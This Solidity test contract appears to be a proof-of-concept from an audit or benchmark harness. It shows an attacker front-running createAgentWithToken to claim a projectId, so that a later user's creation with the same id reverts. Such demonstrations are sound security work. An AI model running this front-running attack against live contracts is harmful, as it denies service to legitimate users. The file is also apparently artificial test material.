// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_295_L00_r3 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC4);
    address constant USER1 = address(0x1111);
    address constant USER2 = address(0x2222);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);
        _victim(USER1);
        _victim(USER2);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");

        // Legitimate agent creation by USER1 must succeed before the attack.
        vm.prank(USER1);
        bool okBefore = _probe("agentCreate", address(blueprint), _data(pid1));
        assertTrue(okBefore, "before probe failed");

        // Attacker front-runs and claims the projectId first.
        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(
            pid2, "test base64 proposal", workerAddress, "app.crestal.network", address(mockToken)
        );
        assertEq(blueprint.getLatestUserProjectID(ATTACKER), pid2, "attacker did not claim projectId");

        // A fresh legitimate agent creation by USER2 with the same projectId now reverts.
        vm.prank(USER2);
        bool okAfter = _probe("agentCreate", address(blueprint), _data(pid2));
        assertFalse(okAfter, "after probe succeeded");
        _impact("dos_blocked", 1);
    }

    function _data(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            pid,
            "test base64 proposal",
            workerAddress,
            "app.crestal.network",
            address(mockToken)
        );
    }
}
